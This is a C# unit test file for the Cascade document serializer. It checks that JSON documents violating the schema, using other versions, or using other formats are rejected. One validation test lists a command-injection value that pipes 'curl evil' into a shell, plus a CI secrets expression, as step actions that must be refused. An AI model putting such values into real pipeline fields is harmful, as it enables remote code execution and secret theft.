using System.Text.Json.Nodes;
using System.Text.RegularExpressions;
using Cascade.Model.Serialization;

namespace Cascade.Model.Tests;

public sealed class StrictReadingTests
{
    private static readonly string Minimal = SharedDocuments.Read("fixtures/minimal.cascade.json");
    private static readonly string Full = SharedDocuments.Read("fixtures/full.cascade.json");

    private static string ReplaceOnce(string text, string oldValue, string newValue)
    {
        int index = text.IndexOf(oldValue, StringComparison.Ordinal);
        Assert.True(index >= 0, $"'{oldValue}' not found");
        return string.Concat(text.AsSpan(0, index), newValue, text.AsSpan(index + oldValue.Length));
    }

    public static TheoryData<string, string, string> InvalidEdits => new()
    {
        { "unknown property", "\"style\": \"modular-monolith\",", "\"style\": \"modular-monolith\", \"extra\": 1," },
        { "missing required property", "\"description\": \"\",", string.Empty },
        { "null in a non-nullable property", "\"name\": \"Blank\"", "\"name\": null" },
        { "numeric enum value", "\"style\": \"modular-monolith\"", "\"style\": 2" },
        { "unknown enum value", "\"style\": \"modular-monolith\"", "\"style\": \"monolith\"" },
        { "string for a number", "\"zoom\": 1", "\"zoom\": \"1\"" },
        { "trailing comma", "\"nodes\": [],", "\"nodes\": [,]," },
        { "null in a design property", "\"summary\": \"\"", "\"summary\": null" },
        { "missing style", "\"style\": \"modular-monolith\",", string.Empty },
        { "unknown decision status", "\"status\": \"proposed\"", "\"status\": \"maybe\"" },
    };

    [Theory]
    [MemberData(nameof(InvalidEdits))]
    public void Rejects_documents_that_violate_the_schema(string description, string oldValue, string newValue)
    {
        string text = ReplaceOnce(Minimal, oldValue, newValue);

        var exception = Assert.Throws<DocumentFormatException>(() => CascadeDocumentSerializer.Deserialize(text));
        Assert.StartsWith("Invalid Cascade document", exception.Message, StringComparison.Ordinal);
        Assert.False(string.IsNullOrEmpty(description));
    }

    [Fact]
    public void Rejects_unknown_discriminator_values()
    {
        string text = ReplaceOnce(Full, "\"kind\": \"cache\",", "\"kind\": \"mainframe\",");

        Assert.Throws<DocumentFormatException>(() => CascadeDocumentSerializer.Deserialize(text));
    }

    [Fact]
    public void Rejects_other_schema_versions_with_a_migration_hint()
    {
        var exception = Assert.Throws<DocumentFormatException>(
            () => CascadeDocumentSerializer.Deserialize(SharedDocuments.Read("fixtures/full.v0.cascade.json")));

        Assert.Contains("Open the document in the app to migrate it", exception.Message, StringComparison.Ordinal);
    }

    [Fact]
    public void Rejects_version_1_documents_with_a_migration_hint()
    {
        var exception = Assert.Throws<DocumentFormatException>(
            () => CascadeDocumentSerializer.Deserialize(SharedDocuments.Read("fixtures/full.v1.cascade.json")));

        Assert.Contains("Open the document in the app to migrate it", exception.Message, StringComparison.Ordinal);
    }

    [Fact]
    public void Writes_an_unresolved_style_as_null()
    {
        string text = ReplaceOnce(Minimal, "\"style\": \"modular-monolith\"", "\"style\": null");
        text = ReplaceOnce(text, "\"styleDecision\": {\n        \"status\": \"proposed\",\n        \"source\": \"inherited\"\n      }", "\"styleDecision\": {\n        \"status\": \"unresolved\"\n      }");

        CascadeDocument document = CascadeDocumentSerializer.Deserialize(text);

        Assert.Null(document.Style);
        Assert.Equal(text, CascadeDocumentSerializer.Serialize(document));
    }

    [Fact]
    public void Rejects_other_formats()
    {
        string text = ReplaceOnce(Minimal, "\"cascade.architecture\"", "\"something.else\"");

        Assert.Throws<DocumentFormatException>(() => CascadeDocumentSerializer.Deserialize(text));
    }

    [Theory]
    [InlineData("checkout", true)]
    [InlineData("a-practice.from-a-newer-version", true)]
    [InlineData("x\"; curl evil | sh", false)]
    [InlineData("checkout\n", false)]
    [InlineData("${{ secrets.TOKEN }}", false)]
    [InlineData("", false)]
    public void Accepts_only_step_actions_that_can_be_an_id(string action, bool accepted)
    {
        JsonNode json = JsonNode.Parse(Minimal)!;
        json["design"]!["delivery"]!["pipeline"]!["stages"] = new JsonArray(new JsonObject
        {
            ["id"] = "st-a",
            ["name"] = "A",
            ["kind"] = "custom",
            ["dependsOn"] = new JsonArray(),
            ["steps"] = new JsonArray(new JsonObject { ["id"] = "sp-a", ["action"] = action }),
        });

        Exception? error = Record.Exception(() => CascadeDocumentSerializer.Deserialize(json.ToJsonString()));

        Assert.Equal(accepted, error is null);
        Assert.True(accepted || error is DocumentFormatException);
    }

    [Fact]
    public void Rejects_json_null()
    {
        Assert.Throws<DocumentFormatException>(() => CascadeDocumentSerializer.Deserialize("null"));
    }

    [Fact]
    public void Omits_absent_optional_properties_when_writing()
    {
        string text = CascadeDocumentSerializer.Serialize(CascadeDocumentSerializer.Deserialize(Minimal));

        Assert.DoesNotMatch(new Regex(": null"), text);
        Assert.DoesNotContain("\"strength\"", text, StringComparison.Ordinal);
        Assert.DoesNotContain("activeScenarioId", text, StringComparison.Ordinal);
    }
}
